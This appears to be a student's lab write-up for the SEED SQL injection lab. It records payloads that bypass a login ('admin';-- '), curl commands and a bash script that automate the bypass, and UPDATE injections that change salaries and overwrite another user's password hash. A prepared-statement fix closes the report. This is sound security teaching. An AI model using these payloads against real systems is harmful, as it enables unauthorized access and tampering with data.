---
tags:
aliases:
created: 2025-12-25 16:37:51
modified: 2026-02-22 16:31:50
visit-later: true
parent:
uid:
---
# Homework 3 - SQL Injection Attack Lab

## Overview
The primary focus of this lab is "SQL Injections" which is ultimately the malicious invocation of SQL queries by unauthorised users who utilise software loopholes. 
___
## Container Set up

Below is an outline of the steps I took to set up the docker container and preparing the environment for this lab.

![[Obsidian_Management/attachments/Pasted image 20251225163757.png|Building Docker Container|center|900]]


![[Obsidian_Management/attachments/Pasted image 20251225163757.png|Building Docker container  Continuation|center|900]]


![[Obsidian_Management/attachments/Pasted image 20251225163818.png|Login Page|center|900]]


![[Obsidian_Management/attachments/Pasted image 20251225170051.png| Shelling into a docker container|center|900]]

### Observations

> [!abstract] Observations
> Docker containers and their generated content are ephemeral by nature. However, database need to be persistent, meaning they should continue to exist even after a container is stopped or destroyed. To do this the database because it is stored on its own volume outside the docker container itself. So even if the docker container is destroyed / corrupted or redeployed the database should remain in tact. 

```yaml
	volumes:
		- ./mysql_data:/var/lib/mysql # This keeps the database persistent even outside the docker container
```

## Task 1: Get Familiar with SQL Statements

![[Obsidian_Management/attachments/Pasted image 20251225172350.png|Accessing the SQL container and running in SQL mode|center|900]]

![[Obsidian_Management/attachments/Pasted image 20251225172814.png|Connecting to database and seeing the tables|center|900]]

![[Obsidian_Management/attachments/Pasted image 20251225172925.png|Probing table|center|900]]
### Observations

> [!abstract] Observations
> This task is a familiarisation with running SQL queries via the command line within the lab virtual machine. So far nothing is related to SQL injections. The most basic SQL Operations Are `SELECT`, `INSERT`, `UPDATE`, `DELETE`. Conditions are preceded with a `WHERE`.
## Task 2.1: SQL Injection Attack from webpage.
### Approach

The key approach I am taking here is only getting the query for the username through while trying to eliminate the password check. I am able to do this because I already know that the required SQL query checks both the input username first and then the input password's hash again the hash on the database. My goal is to ensure the username check is validated while the password check does not execute.

**Username**: `admin';--
**Password**: 1234 $\rightarrow$ irrelevant in this task, just a place holder
### First attempt
During my first attempt I kept getting the following error below. After some research I realised that I have to leave a trailing white space after the `--` expression for what follows it to be rendered as a node. It was syntactical

```bash
There was an error running the query [You have an error in your SQL syntax; check the manual that corresponds to your MySQLi server version for the right syntax to use near '--' and Password='da39a3ee5e6b4b0d3255bfef95601890afd80709'' at line 3]\n
```

### Second attempt
Once I corrected my injected SQL (I placed a space after the `--`) my attack was successful. I also realised I was even able to keep the password field **empty** as it wasn't marked required by the page's front matter.

**Username**: `admin';-- 


![[Obsidian_Management/attachments/Pasted image 20251226002452.png|Successful injection|center|900]]

### Observations
> [!abstract] Observations
> By utilising SQL syntax and "Commenting" the part of the SQL query that I don't want executed I made sure to bypass the password verification to access the admin's account and gain access to employee information. The primary syntax technicality was that I must leave a white space after `--` for what succeeds it to be rendered as an inline comment and not executed as part of the query. This is an example to demonstrate the simplicity of executing an SQL injection attack with some knowledge regarding the structure of the database. it does make me wonder if adding *ambiguity* on some level to database naming would add some layer of protection.
## Task 2.2: SQL Injection Attack from command line
For this task I am essentially redoing the previous task but via the command line. I will be using `curl`, which is a **CLI** utility to transfer data via **URLs** (HTTP/HTTPS).

The primary modification I need to make is that I need to encode the character for **whitespace** and **single quote** to `%20` and `%27`, respectively.

| **Expression**   | Ecoding |
| ---------------- | ------- |
| Whitespace ( )   | %20     |
| single quote (') | %27     |

```bash
curl "http://www.seed-server.com/unsafe_home.php?username=admin%27;--%20&Password=11" > output.txt
```
### Execution & Output

![[Obsidian_Management/attachments/Pasted image 20251226124644.png|CLI Execution|center|900]]


![[Obsidian_Management/attachments/Pasted image 20251226124823.png|Outputfile and execution|center|1000]]


#### Output
### Observations
>[!abstract] Observations
> This task was in essence similar to to task 2.1. The only meaningful change was the medium that we used to execute the attack. Instead of using a traditional browser we used curl. This is important because it means we write more eloquent scripts that would allow us to automate the process and even employ more sophisticated brute force approaches which would drastically boost our attack's efficacy and efficiency. A simple bash script would be able to try endless variation of SQL attacks until 1 attack is successful. I have demonstrated a simple script that would auto execute the attack and extract the content as an html page below.

#### Script
```sh
#!/bin/bash

# 1. Define your variables

INJECT_QUERY="username=admin%27;--%20&Password=11"

# Eexcuting exploit
curl "http://www.seed-server.com/unsafe_home.php?${INJECT_QUERY}" > exploit_output.html

echo "Task completed."
```

![[Obsidian_Management/attachments/Pasted image 20251226161940.png|Script Output|center|1000]]
## Task 2.3: Append a new SQL statement.

 For this task I must use use SQL injection to transform the login query into **two SQL statements** by injecting a semicolon (`;`) so that the second statement can modify the database (e.g., `UPDATE` / `DELETE`), not just read from it. The task asks us to use SQL injection to transform the login query into two SQL statements by injecting a semicolon (`;`) so that the second statement can **modify** the database (`UPDATE` / `DELETE`), not just read from it.
 
 For this task I'll attempt injecting the `UPDATE` operation below to change the admin's email to my own email.

```SQL
UPDATE credential SET Email="malicious@email.com" WHERE Name = "Admin";
```

### Payload

```SQL
admin'; UPDATE credential SET Email='malicious@email.com' WHERE Name = "Admin";--
```

### Attempts
I attempted to inject a statement separator `;` followed by a second statement.  I received an error about the second SQL statement

![[Obsidian_Management/attachments/Pasted image 20251226131249.png|Error Message|center|1000]]

### Countermeasure

#### General Countermeasures from the textbook
To understand the counter measures in place for this vulnerability I referred to the textbook. Some of the defensives or counter measures that are taken include:
- Escaping
- Input Filtering by bad lists: Reject known-bad input or SQL-reserved keywords (drop, shutdown insert)
- Positive validation (whitelists): expression, terms or tokens that are considered acceptable.

Additional countermeasures I found interesting that might not be directly relevant is that SQL queries can be converted to binaries prior to execution that way upon execution any SQL injection would be ineffective as it would only be treated as a value place holder.

#### Discovery: Countermeasure Preventing Two SQL Statements from execution
After some research I figured I have to redirect my efforts to wards investigating the `unsafe_home.php` file and researching how the specific SQL library utilised by this projects is used. I learn that there are essentially two modes of execution. Single statements and mutli-statement and each query type generate a different result format(Multi statement would be a high order data structure).

In MySQLi, `$conn->query()` is intended for **a single SQL statement**. Executing multiple statements separated by `;` requires enabling the MySQLi client “multi-statement” capability and using **`mysqli::multi_query()`**. Since this application uses **`mysqli::query()`** and does not enable multi-statements, therefore, MySQLi will not execute the injected second statement. As a result, it **prevents stacked queries** (two statements in a single request), which blocks direct `UPDATE/DELETE` via `;`.

This attack is blocked by the way the backend executes SQL:
- The PHP code uses **MySQLi** and runs the login SQL using:
  - `$conn = new mysqli(...)`
  - `$conn->query($sql)`

### Observations 
> [!abstract] Observations
Having counter measures in place to prevent execution of multiple SQL queries is important and almost standardised to prevent SQL injections. This is because executing multiple queries can open up a different level of exposure to the attacker. For this specific example the countermeasure is: **multi-statement/stacked query execution is disabled at the API usage level** because the application uses `mysqli->query()` (single statement) rather than `mysqli->multi_query()` with multi-statements enabled. This prevents turning one SQL query into two via `;`. This limits  attacks to single-statement SQL injection techniques only.


## Task 3.1: Modify your own salary.
For this task I am a malicious internal attacker. So I should already having some access to the system. I will start by logging into Alice's account with the previous exploit, but in reality I would be using a my actual username and password.

 Firstly I have to determine which column to include my injection in. It definitely **should not** be password as it gets hashed before it is pushed to the database, so that would not work. Since A Alice I would have access to my own employer information such as my ID, email or nickname. I could use any of those as a the unique identifier when exciting my injection.
### Payload discovery
I attempts a variety of payloads in the `Nickname` field. Below is a table outlining these payloads and the outcome. 

| Attempt | Query                                                      | **Outcome**                                                          | Succesful    |
| ------- | ---------------------------------------------------------- | -------------------------------------------------------------------- | ------------ |
| 1       | ```alice', salary=50000 WHERE email='alice@email.com'--``` | **failed**                                                           | $\times$     |
| 2       | ```alice', Salary=50000 WHERE ID = 1;#```                  | **succeded** `#` disregard everything that comes after it in a query | $\checkmark$ |
| 3       | ```alice', Salary=50000 --```                              | **succeded** but changes everyone's salaries                         | $\times$     |
| 4       | ```alice', Salary='50000```                                | **succeeded**: but string format for salary                          | $\times$     |
| 5       | `alice', Salary=50000, email='alice@email.com`             | succeeded and correct format for salary                              | $\checkmark$ |
| 6       | `Alice', Salary=50000 WHERE Name='Alice' --`               | succeeded and correct slary format                                   | $\checkmark$ |
| 7       | `Alice', Salary=50000 WHERE ID=1;--  `                     | succeeded and correct slary format                                   | $\checkmark$ |

Initially I was making the mistake of using `EID` instead of the actual `ID` in my queries. I wanted to experiment with different queries out of curiosity and I listed my findings above. I am going to proceed with **attempt 7**'s query.
### Execution
Actual Executed statement after injection `Alice', Salary=50000 WHERE ID=1;--  `

```SQL
UPDATE credential SET
nickname='Alice' Salary=50000    -> inejcted
WHERE ID = 1;--                   -> Query termiantes here
-- email=’$input_email’,            -> ignored
-- address=’$input_address’,        -> ignored
-- Password=’$hashed_pwd’,          -> ignored
-- PhoneNumber=’$input_phonenumber’ -> ignored
-- WHERE ID=$id;                    -> ignored
```

### Alice's New Salary
![[Obsidian_Management/attachments/Pasted image 20251226142013.png|Alice's salary on the website frontmatter|center|500]]

![[Obsidian_Management/attachments/Pasted image 20251226165553.png|Alice's Salary in the Database|center|900]]

### Observation

> [!abstract] Observations
 While a `SELECT` injections leaks information, injecting more intrusive operations (such as `UPDATE`, `INSERT` or `DELETE`)  allows data manipulation essentially violating data integrity which is can be more catastrophic in certain situations as these modification can go unaccounted for. The damage is not not temporary as it persists long after the attack unless detected. This could be used to incriminate someone as it can violate non-repudiation or for privilege escalation. This introduces an endless array of new exploits and security vulnerabilities.

## Task 3.2: Modify other people’ salary
For this task I will modify Boby's salary while I am logged into the system as Alice. This will be relatively similar to the previous task.
### Payload
Either one of these queries should execute successfully and modify Boby's salary. Either by **ID** or **Name**.
```sql
Boby', Salary=1 WHERE ID=2;-- 
```

```sql
Boby', Salary=1 WHERE Name='Boby';--  
```

### Execution
![[Obsidian_Management/attachments/Pasted image 20251226184254.png|Injecting the SQL|center|500]]


![[Obsidian_Management/attachments/Pasted image 20251226184203.png|Boby's modified salary|center|1000]]
### Observation

> [!abstract] Observation
While the SQL injection technique remains identical to previous tasks, the attacker's objective shifts from **self-promotion** to **targeted sabotage** editing Boby's password as Alice. This demonstrates a critical escalation: the same vulnerability now facilitates **privilege boundary violations** and **lateral account compromise**. An adversary is no longer limited to boosting their own attributes but can manipulate or impersonate other users, transforming a data integrity flaw into an attack vector for targeted harm, reputation damage, or unauthorized access.
## Task 3.3: Modify other people’ password.
So the primary trick here is that I know the password is a sha1 stored. So I need to store the sha1 of the password which I would like to use to log into Boby's account. I decided the password will be "foo bar baz" which is has a **sha1 hash-value**  of **c7567e8b39e2428e38bf9c9226ac68de4c67dc39**. I will inject SQL to replace Boby's current password hash with `c7567e8b39e2428e38bf9c9226ac68de4c67dc39`

 ### Payload
```sql
Boby', Password='c7567e8b39e2428e38bf9c9226ac68de4c67dc39' WHERE ID=2;--
```

### Execution and Output

![[Obsidian_Management/attachments/Pasted image 20251226142818.png|Database prior to modify Boby's password hash|center|900]]

![[Obsidian_Management/attachments/Pasted image 20251226142834.png|Database after modifying bob's password hash|center|900]]

### Verifying Login works 
![[Obsidian_Management/attachments/Pasted image 20251226142855.png|Succesful login to Boby's Profile|center|1000]]

#### Curl Attempt
```bash
curl -i "http://www.seed-server.com/unsafe_home.php?username=Boby&Password=foo%20bar%20baz"
```

![[Obsidian_Management/attachments/Pasted image 20251226191517.png|Successful login|center|1000]]

### Observation
> [!abstract] Observations
> Just like the previous task this is once again a demonstration of  critical escalation: where wen execute attacks of **lateral account compromise**. Now that Alice has control of Boby's account Boby has lost has the property of non-repudiation and Alice can commit illegal or malicious activity in his name.

## Task 4: Countermeasure — Prepared Statement

### Underlying Concepts
- **SQL injection** happens when an application builds an SQL query by **concatenating user input** into the query string. If the input contains SQL syntax (quotes, operators, comments), it can **change the meaning** of the query.
- One practical approach to circumvent this is **Prepared statements**. This means we separate:
  1) the **SQL code** (structure of the query), and  
  2) the **data values** (user inputs).
- The database **parses/compiles** the query with placeholders first, then the app **binds parameters**. Bound parameters are treated strictly as **literal data**, not executable SQL.

> What I need to do for this task is to edit the `unsafe.php` file which contains some of the logic of how SQL queries are handled for this project. I will then directly test queries on the live containers to see if implementing **prepared Statements** patterns will prevent my previous SQL injections attacks. I chose to do this using the `unsafe.php` file within the docker container as it was easier for me to live debug and reload the page on the spot to see if the desired functionality was achieved. 

> **Note**: editing inside the container is convenient for testing, but for a persistent fix the same change should be applied to the source code used to build the container image.


### Navigating to the unsane Directory
![[Obsidian_Management/attachments/Pasted image 20251226201216.png|Navigating directories within the container to find the unsafe file|center|1000]]


![[Obsidian_Management/attachments/Pasted image 20251226201336.png|using nano to edit the target file|center|1000|]]

### Testing previous exploits
```sql
admin';-- 
```

![[Obsidian_Management/attachments/Pasted image 20251226202524.png|Testing previous exploits prior to making any edits|center|1000]]

### Editing unsafe.php
**File edited:** `defense/unsafe.php` (inside container it was `/var/www/SQL_Injection/defense/unsafe.php`). I used nano CLI editor for this task. I have never used php before so I read up on the syntax first before I got started. I also had to research what is the correct standard / convention for preparing SQL statement using MySQLi.

### Researching how to correctly build SQL with string concatenation
I found a PHP source specifically for this application [^1]

> [!danger] What NOT to do
> ```php
> WHERE name='$input_uname' AND Password='$hashed_pwd'
> ```

> [!success] Correct approach
> ```php
> // Prepare SQL with placeholders (?) - just like in python
> $stmt = $conn->prepare("... WHERE name = ? AND Password = ?");
> 
> // Bind parameters to those placeholders using `ind_param()
> $stmt->bind_param("ss", $input_uname, $hashed_pwd);
> 
> // Execute
> $stmt->execute();
> ```

#### Vulnerable code (before)
The current code concatenates SQL which is what I  want to resolve by using a prepared statement instead:
- It directly inserted `$input_uname` and `$hashed_pwd` into: `WHERE name='$input_uname' and Password='$hashed_pwd'`. This allowed an attacker to inject SQL via `username` because the input became part of the SQL syntax.
#### Fixed code (after) \[prepare → bind → execute → fetch\]
I replaced the concatenated query with a **prepared statement** using placeholders:
- `WHERE name = ? AND Password = ?`
- Then bound parameters using `bind_param("ss", $input_uname, $hashed_pwd)`
> Below is the code after I modified with notes

```php
<?php

// Boilerpalte: Function to create a sql connection.
function getDB() {
  $dbhost="10.9.0.6";
  $dbuser="seed";
  $dbpass="dees";
  $dbname="sqllab_users";

  // Boilerplate: Create a DB connection
  $conn = new mysqli($dbhost, $dbuser, $dbpass, $dbname);
  if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error . "\n");
  }
  return $conn;
}

// Variables for username and password
$input_uname = $_GET['username'];
$input_pwd = $_GET['Password'];
$hashed_pwd = sha1($input_pwd);

// create a connection
$conn = getDB();


// ------------------------------------
// Modifications Begin here
// -----------------------------------
// Declare prepared_statement variable 
$prepared_statement = $conn->prepare(
  "SELECT id, name, eid, salary, ssn
   FROM credential
   WHERE name = ? AND Password = ?"
);

//Bound parameters to the placeholders. "ss" means: first param is string, second param is string. 
$prepared_statement->bind_param("ss", $input_uname, $hashed_pwd);

//Execute the prepared query. 
$prepared_statement->execute();

// ------------------------------------
// Modifications End here
// -----------------------------------

// do the query
$result = $prepared_statement->get_result();
if ($result->num_rows > 0) {
  // only take the first row 
  $firstrow = $result->fetch_assoc();
  $id     = $firstrow["id"];
  $name   = $firstrow["name"];
  $eid    = $firstrow["eid"];
  $salary = $firstrow["salary"];
  $ssn    = $firstrow["ssn"];
}

// clsoe preapred statement
$prepared_statement->close();

// close the sql connection
$conn->close();
?>
```
### Post edit testing
> Now when I run the same exploit I did before I can't access the admin account like I used to

![[Obsidian_Management/attachments/Pasted image 20251226204732.png|Previous exploits are no longer working after using prepared statements|center|1000]]

![[Obsidian_Management/attachments/Pasted image 20251227000149.png|Checking row returns before and after fixing exploit|center|1000]]
### Observation
- **Normal behaviour still works**
    - Using a real username + correct password returns the user’s row (id, name, eid, salary, ssn) as before.
- **Injection attempts fail**
    - When I tried typical SQL Injection input in the `username` field, the login no longer bypassed authentication(as shown above).
    - The query returned **0 rows**, because the injected text was treated as a plain string rather than SQL syntax.
- **Conclusion**
    - Switching from dynamic SQL string building to **prepared statements** successfully prevents SQL injection in this login query while preserving legitimate functionality.

> [!abstract] Observations
> This last task is a demonstration of how to effectively mitigate SQL injection attacks. While this specific mitigation was library specific the essence of the approach is to follow a prepared statement patter within the code. Where an SQL query is not parsed with the input but rather parsed as an sql query first then place holders are substituted within he query just prior to execution.

[^1]: https://www.php.net/manual/en/mysqli.quickstart.prepared-statements.php